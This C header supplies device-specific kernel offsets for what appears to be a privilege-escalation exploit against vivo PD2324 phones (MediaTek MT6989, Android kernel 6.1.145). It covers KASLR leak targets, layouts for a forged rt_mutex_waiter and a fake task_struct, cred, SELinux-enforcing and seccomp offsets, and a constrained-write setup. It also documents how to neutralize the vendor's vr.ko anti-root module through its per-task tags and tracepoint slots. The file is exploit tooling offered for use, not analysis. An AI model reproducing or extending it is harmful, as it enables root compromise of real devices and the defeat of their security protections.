#ifndef OFFSET_H
#define OFFSET_H

/*
 * Target: vivo PD2324
 * SoC:    MediaTek Dimensity 9300+ (MT6989)
 * Kernel: 6.1.145-android14-11-maybe-dirty
 * Build:  vivo/PD2324/PD2324:14/UP1A.231005.007/compiler260611211957:user/release-keys
 *
 * Symbols from img/kernel via vmlinux-to-elf; struct offs inherited from same-KMI PD2417 BTF unless noted.
 * Struct offsets verified against disassembly.
 */

#define BUILD_VARIANT_LABEL "pd2324_mt6989_6.1.145"
#define BUILD_FINGERPRINT "vivo/PD2324/PD2324:14/UP1A.231005.007/compiler260611211957:user/release-keys"

/* ── Memory layout ─────────────────────────────────────────────────────── */
/* DTB: memory { reg = <0x00 0x80000000 0x00 0x40000000>; }               */
#define KIMAGE_TEXT_BASE             0xffffffc008000000ULL
#define KERNEL_STEXT_OFFSET          0x10000ULL
#define P0_PAGE_OFFSET               0xffffff8000000000ULL
#define P0_PHYS_OFFSET               0x80000000ULL
#define P0_KERNEL_PHYS_LOAD          0x80000000ULL
#define KERNELSNITCH_IDENTITY_START  0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END    0xffffff9000000000ULL
#define DIRECT_MAP_BASE              0xffffff8000000000ULL
#define DIRECT_MAP_END               0xffffff9000000000ULL
#define VMEMMAP_START                0xfffffffe00000000ULL
/* Clean-boot filemap/misc_fops runs confirmed the MT6989 0x40000000 memstart. */
#define PAGE_PHYS_OFFSET_ALLOW_400M_FALLBACK_DEFAULT 1
#define PRELOAD_LOG_HOST_MIRROR_DEFAULT 1
#define TRACEFS_KPTR_OFF_DEFAULT     0x2EF804ULL

#define PSELECT_WAITER_WORD_SHIFT    0

/* ── Core kernel symbols (image-relative offsets) ───────────────────────── */

/* ashmem */
#define ASHMEM_MISC_BASE_OFF           0x22bb730ULL  /* ashmem_miscs[0]       */
#define ASHMEM_MISC_FOPS_OFF           0x22bb740ULL  /* &ashmem_miscs+0x10   */
#define ASHMEM_UNPINNING_MISC_FOPS_OFF           0x22bb790ULL
#define ASHMEM_IGNORE_READ_MISC_FOPS_OFF           0x22bb7e0ULL
#define ASHMEM_IGNORE_EXEC_MISC_FOPS_OFF           0x22bb830ULL
#define ASHMEM_FOPS_OFF              0x01291388ULL  /* ashmem_fops struct   */
#define ASHMEM_UNPINNING_FOPS_OFF    0x01291498ULL
#define ASHMEM_IGNORE_READ_FOPS_OFF  0x012915a8ULL
#define ASHMEM_IGNORE_EXEC_FOPS_OFF  0x012916b8ULL
#define ASHMEM_IOCTL_OFF           0xca806cULL
#define ASHMEM_COMPAT_IOCTL_OFF           0xca8994ULL  /* compat_ashmem_ioctl  */
#define ASHMEM_MMAP_OFF           0xca89ecULL
#define ASHMEM_OPEN_OFF           0xca8c10ULL
#define ASHMEM_RELEASE_OFF           0xca8cb0ULL
#define ASHMEM_SHOW_FDINFO_OFF           0xca8d38ULL

/* configfs */
#define CONFIGFS_READ_ITER_OFF           0x4c22b4ULL
#define CONFIGFS_BIN_WRITE_ITER_OFF           0x4c27e4ULL

/* generic VFS helpers                                                        */
/* copy_splice_read does not exist in 6.1; generic_file_splice_read is used   */
#define COPY_SPLICE_READ_OFF           0x442820ULL  /* generic_file_splice_read */
#define NOOP_LLSEEK_OFF           0x3f4d74ULL

/* core scheduler / init */
#define INIT_TASK_OFF                0x0210fb40ULL
#define INIT_CRED_OFF                0x02122430ULL
#define ROOT_TASK_GROUP_OFF          0x0234a740ULL
#define FAIR_SCHED_CLASS_OFF           0x1631e68ULL

/* SELinux                                                                    */
/* selinux_state is the struct; byte 0 is the enforcing flag (see             */
/* sel_read_enforce: LDRB W3,[X8,#selinux_state@PAGEOFF])                    */
#define SELINUX_BLOB_SIZES_OFF           0x16335e0ULL
#define SELINUX_ENFORCING_OFF           0x247fb98ULL  /* = selinux_state addr  */
#define SECURITY_HOOK_HEADS_OFF           0x1632ed0ULL

/* slab allocator                                                             */
#define KMALLOC_CACHES_OFF           0x1632a08ULL

/* pipe                                                                       */
#define ANON_PIPE_BUF_OPS_OFF        0x01119550ULL
/* pipefifo_fops.write_iter is pipe_write on this 6.1.145 build */
#define PIPEFIFO_FOPS_OFF            0x01119440ULL
#define PIPE_WRITE_OFF           0x404698ULL

/* ── Computed kernel addresses ─────────────────────────────────────────── */
#define ASHMEM_MISC_BASE   (KIMAGE_TEXT_BASE + ASHMEM_MISC_BASE_OFF)
#define ASHMEM_MISC_FOPS   (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_UNPINNING_MISC_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_UNPINNING_MISC_FOPS_OFF)
#define ASHMEM_IGNORE_READ_MISC_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_IGNORE_READ_MISC_FOPS_OFF)
#define ASHMEM_IGNORE_EXEC_MISC_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_IGNORE_EXEC_MISC_FOPS_OFF)
#define ASHMEM_FOPS        (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_UNPINNING_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_UNPINNING_FOPS_OFF)
#define ASHMEM_IGNORE_READ_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_IGNORE_READ_FOPS_OFF)
#define ASHMEM_IGNORE_EXEC_FOPS \
  (KIMAGE_TEXT_BASE + ASHMEM_IGNORE_EXEC_FOPS_OFF)
#define ASHMEM_IOCTL       (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP        (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN        (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE     (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER      (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ   (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK        (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK          (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_CRED          (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
#define ROOT_TASK_GROUP    (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define FAIR_SCHED_CLASS   (KIMAGE_TEXT_BASE + FAIR_SCHED_CLASS_OFF)
#define SELINUX_BLOB_SIZES (KIMAGE_TEXT_BASE + SELINUX_BLOB_SIZES_OFF)
#define SELINUX_ENFORCING  (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES     (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS  (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define PIPEFIFO_FOPS      (KIMAGE_TEXT_BASE + PIPEFIFO_FOPS_OFF)
#define PIPE_WRITE         (KIMAGE_TEXT_BASE + PIPE_WRITE_OFF)

/* ── SLIDE (KASLR leak) targets ─────────────────────────────────────────── */
/*
 * SLIDE_NFULNL_LOGGER    — nfulnl_logger struct, leaked via boot_id
 * SLIDE_LOGGERS_0_1      — loggers[] slot (nfulnl_logger - 0xb8)
 * SLIDE_RANDOM_BOOT_ID_DATA — random_table boot_id ctl_table.data field addr
 *                          (the pointer *to* the UUID buffer, not the buffer)
 *                          random_table @ 0x02276708, boot_id entry [4] @ +0x100,
 *                          .data field @ 0x02276810
 * SLIDE_NFULNL_LOG_PACKET — nfulnl_log_packet function (for boot_id leak decode)
 * SLIDE_BOOTID_LEAK_SOURCE — nfulnl_logger + 0x10 (data alias)
 * SLIDE_SYSCTL_BOOTID    — sysctl_bootid ctl_table UUID data
 */
#define SLIDE_NFULNL_LOGGER_OFF          0x02102ee0ULL  /* nfulnl_logger     */
#define SLIDE_LOGGERS_0_1_OFF            0x02102e28ULL  /* loggers[0] slot   */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF           0x2276810ULL  /* random_table boot_id .data */
#define SLIDE_NFULNL_LOG_PACKET_OFF           0xe951c8ULL  /* nfulnl_log_packet */
#define SLIDE_BOOTID_LEAK_SOURCE_OFF     (SLIDE_NFULNL_LOGGER_OFF + 0x10ULL)
#define SLIDE_BOOTID_LEAK_VALUE_OFF      SLIDE_NFULNL_LOG_PACKET_OFF
#define SLIDE_INIT_TASK_OFF              INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF        ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF           0x24a1190ULL  /* sysctl_bootid UUID */

#define SLIDE_NFULNL_LOGGER_IMAGE  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE    (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE      (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE  (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* ── CEA / page layout within kernel page ──────────────────────────────── */
#define LOCK_OFF       0x1350
#define W0_OFF         0x2220
#define FOPS_OFF       0x1000
#define SCRATCH_OFF    0x3000
#define RIGHT_OFF      0x4440
#define LEFT_OFF       0x5550
#define FAKE_TASK_OFF  0x3200

/* ── rt_mutex_waiter structure offsets (GKI 6.1.145 AArch64) ───────────── */
#define WAITER_LOCAL_OFF          0x80
#define WAITER_TREE_ENTRY_OFF     0x00
#define WAITER_PI_TREE_ENTRY_OFF  0x18
#define WAITER_TASK_OFF           0x30
#define WAITER_LOCK_OFF           0x38
#define WAITER_WAKE_STATE_OFF     0x40
#define WAITER_PRIO_OFF           0x44
#define WAITER_DEADLINE_OFF       0x48
#define WAITER_WW_CTX_OFF         0x50

/* Forged waiter (as placed by pselect fdset / CEA page) */
/*
 * Only FAKE_WAITER_PI_TREE_ENTRY_OFF differs from GKI 6.6 layout.
 * Invariant: waiter_base + WAITER_LOCK_OFF == W0_OFF + FAKE_WAITER_LOCK_OFF
 *   waiter_base = W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF - WAITER_PI_TREE_ENTRY_OFF
 *              = W0_OFF + 0x38 - 0x18 = W0_OFF + 0x20
 *   waiter_base + WAITER_LOCK_OFF = W0_OFF + 0x20 + 0x38 = W0_OFF + 0x58 ✓
 */
#define FAKE_WAITER_TREE_PRIO_OFF        0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF    0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF    0x38
#define FAKE_WAITER_PI_TREE_PRIO_OFF     0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF             0x50
#define FAKE_WAITER_LOCK_OFF             0x58
#define FAKE_WAITER_WAKE_STATE_OFF       0x60
#define FAKE_WAITER_WW_CTX_OFF           0x68

/* ── Fake task_struct fields ──────────────────────────────────────────── */
/* 6.1.145-android14-11 task_struct layout — verified from on-device BTF   */
/* (TASK_COMM_OFF=0x848, prio at 0x84, pi_lock at 0x924)                   */
#define FAKE_TASK_STATE_OFF        0x30
#define FAKE_TASK_STACK_OFF        0x38
#define FAKE_TASK_USAGE_OFF        0x40
#define FAKE_TASK_ON_CPU_OFF       0x4c
#define FAKE_TASK_RECENT_USED_CPU_OFF 0x78
#define FAKE_TASK_WAKE_CPU_OFF     0x7c
#define FAKE_TASK_ON_RQ_OFF        0x80
#define FAKE_TASK_PRIO_OFF         0x84
#define FAKE_TASK_NORMAL_PRIO_OFF  0x8c
#define FAKE_TASK_SCHED_CLASS_OFF  0x340
#define FAKE_TASK_TASK_GROUP_OFF   0x348
#define FAKE_TASK_NR_CPUS_ALLOWED_OFF 0x48c
#define FAKE_TASK_CPUS_PTR_OFF     0x490
#define FAKE_TASK_CPUS_MASK_OFF    0x4a0
#define FAKE_TASK_PI_LOCK_OFF      0x924
#define FAKE_TASK_WAKE_Q_OFF       0x928
#define FAKE_TASK_PI_WAITERS_OFF   0x938
#define FAKE_TASK_PI_TOP_TASK_OFF  0x948
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x950
#define FAKE_STACK_OFF             0x4800

/* ── configfs binary attribute (CFG) offsets ────────────────────────────── */
#define CFG_PAGE_OFF              16
#define CFG_NEEDS_READ_FILL_OFF   80
#define CFG_BIN_BUFFER_OFF        88
#define CFG_BIN_BUFFER_SIZE_OFF   96
#define CFG_CB_MAX_SIZE_OFF       100

/* ── task_struct field offsets ──────────────────────────────────────────── */
/* All offsets verified from on-device BTF (6.1.145-android14-11)           */
#define MM_OWNER_OFF           824     /* mm_struct.owner @ +0x338           */
#define TASK_PID_OFF           0x630
#define TASK_TGID_OFF          0x634
#define TASK_REAL_PARENT_OFF   0x640
#define TASK_ATOMIC_FLAGS_OFF  0x5f0
#define TASK_REAL_CRED_OFF     0x830
#define TASK_CRED_OFF          0x838
#define TASK_COMM_OFF          0x848
#define TASK_TASKS_OFF         0x550
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF       0x900
/* 6.1.145 boot/BTF-aligned struct file layout */
#define FILE_FOP_OFF           0x28

/* ── vivo vr.ko anti-root per-task tag ──────────────────────────────────── */
/*
 * vr.ko tags every shell/app-origin task in its android_rvh_commit_creds probe
 * (sub_8068) and kills it from the sys_exit tracepoint probe (sub_8008) the
 * moment it runs with euid/fsuid 0. The tag is two bytes plus a thread_info
 * flag bit:
 *   task+0x04         : tag byte A (PD2324 vr.ko LDRB; was 0x06 on PD2417)
 *   task+0x2c         : tag byte B (set to 1 when tagged)   [must match byte A;
 *                                    an out-of-sync pair is itself a kill]
 *   thread_info.flags : bit 0x400 = syscall-tracepoint work bit, set so sys_exit
 *                                    fires for the task (one below TIF_SECCOMP)
 * Offsets recovered from vr.ko disassembly (extracted_modules/vr.ko), not from a
 * vmlinux with the exact vivo thread_info/task_struct layout — verify on-device
 * by reading these bytes from a known shell/app task (they should read 1).
 */
#define VR_TAG_A_OFF           0x4
#define VR_TAG_B_OFF           0x2c
#define VR_SYSCALL_TP_FLAG     0x400ULL

/*
 * PD2417 6.1 vr.ko global neutralize:
 *   __tracepoint_android_rvh_commit_creds -> sub_8068
 *   __tracepoint_sys_exit                 -> sub_8004
 *   IDA linear off_1B3C0                 -> .data..ro_after_init + 0x50
 *
 * Important: 0x1B3C0 is the IDA linear address in the whole-image database,
 * not a live text-relative offset. Under the current ELF / live section layout:
 *   .data..ro_after_init start = live_text + 0x5120
 *   sys_exit trampoline slot   = .data..ro_after_init + 0x50
 *   related workqueue slot     = .data..ro_after_init + 0x150
 *
 * Root-assisted debug should therefore prefer live sysfs section translation
 * (/sys/module/vr/sections/...) over blindly treating 0x1B3C0 as a runtime
 * offset.
 */
#define SYS_EXIT_TP_OFF           0x22f3600ULL
#define RVH_COMMIT_CREDS_TP_OFF           0x230b318ULL
#define SYS_EXIT_TP                    (KIMAGE_TEXT_BASE + SYS_EXIT_TP_OFF)
#define RVH_COMMIT_CREDS_TP            (KIMAGE_TEXT_BASE + RVH_COMMIT_CREDS_TP_OFF)
#define TRACEPOINT_FUNCS_OFF           0x40
#define TRACEPOINT_FUNC_STRIDE         0x18
#define TRACEPOINT_FUNC_FUNC_OFF       0x00
#define TRACEPOINT_FUNC_DATA_OFF       0x08
#define VR_KERNEL_IMAGE_MAX            0x04000000ULL
#define VR_COMMIT_CREDS_PROBE_OFF      0x8068ULL
#define VR_SYSEXIT_PROBE_OFF           0x8004ULL
#define VR_SYSEXIT_DISPATCH_SLOT_OFF   0x1b3c0ULL /* raw IDA linear fallback */
#define VR_SYSEXIT_GATE_RO_OFF         0x50ULL
#define VR_WORKQUEUE_DISPATCH_RO_OFF   0x150ULL
#define VR_TEXT_SECTION_IMAGE_OFF      0x8000ULL
#define VR_RO_AFTER_INIT_IMAGE_OFF     0xd120ULL
#define VR_SYSEXIT_GATE_IMAGE_OFF      \
  (VR_RO_AFTER_INIT_IMAGE_OFF + VR_SYSEXIT_GATE_RO_OFF)
#define VR_WORKQUEUE_DISPATCH_IMAGE_OFF \
  (VR_RO_AFTER_INIT_IMAGE_OFF + VR_WORKQUEUE_DISPATCH_RO_OFF)

/* ── cred structure offsets ─────────────────────────────────────────────── */
/* Verified from on-device BTF (6.1.145-android14-11): cred layout           */
/* uid@4, securebits@36, cap_inheritable@40, security@120                    */
#define CRED_UID_OFF           4
#define CRED_SECUREBITS_OFF    36
#define CRED_CAPS_OFF          40
#define CRED_SECURITY_OFF      120
#define SELINUX_CRED_BLOB_OFF  0
#define SELINUX_CRED_OSID_OFF  0
#define SELINUX_CRED_SID_OFF   4

/* ── seccomp offsets ────────────────────────────────────────────────────── */
#define SECCOMP_MODE_OFF          0x00
#define SECCOMP_FILTER_COUNT_OFF  0x04
#define SECCOMP_FILTER_OFF        0x08
#define TIF_SECCOMP_BIT           11
#define PFA_NO_NEW_PRIVS_BIT      0

/* ── struct page / slab offsets ─────────────────────────────────────────── */
#define STRUCT_PAGE_SIZE              0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF         0x18
#define STRUCT_PAGE_TYPE_OFF          0x30

/* ── pipe_buffer offsets ─────────────────────────────────────────────────── */
#define PIPE_BUFFER_SIZE      0x28
#define PIPE_BUFFER_SLOTS     32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

/* ── struct file_operations slot offsets ────────────────────────────────── */
#define FOPS_OWNER_OFF        0x00
#define FOPS_LLSEEK_OFF       0x08
#define FOPS_READ_OFF         0x10
#define FOPS_WRITE_OFF        0x18
#define FOPS_READ_ITER_OFF    0x20
#define FOPS_WRITE_ITER_OFF   0x28
#define FOPS_IOCTL_OFF        0x50
#define FOPS_COMPAT_IOCTL_OFF 0x58
#define FOPS_MMAP_OFF         0x60
#define FOPS_OPEN_OFF         0x70
#define FOPS_RELEASE_OFF      0x80
#define FOPS_SPLICE_READ_OFF  0xc0
#define FOPS_SHOW_FDINFO_OFF  0xe0

/* ── Custom write (tokay-style constrained write) ──────────────────── */
#define PSELECT_WRITE_SHAPE_DEFAULT 1
#define FAKE_TASK_UCLAMP_REQ_OFF 0x350
#define FAKE_TASK_UCLAMP_OFF 0x358
#define FAKE_UCLAMP_ACTIVE_BIT 16
#define FAKE_UCLAMP_MIN_ACTIVE (1U << FAKE_UCLAMP_ACTIVE_BIT)
#define FAKE_UCLAMP_MAX_ACTIVE \
  (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT))

#include "../_shared/vivo-mt6989-gki-6.1.145-contract.h"

#endif /* OFFSET_H */
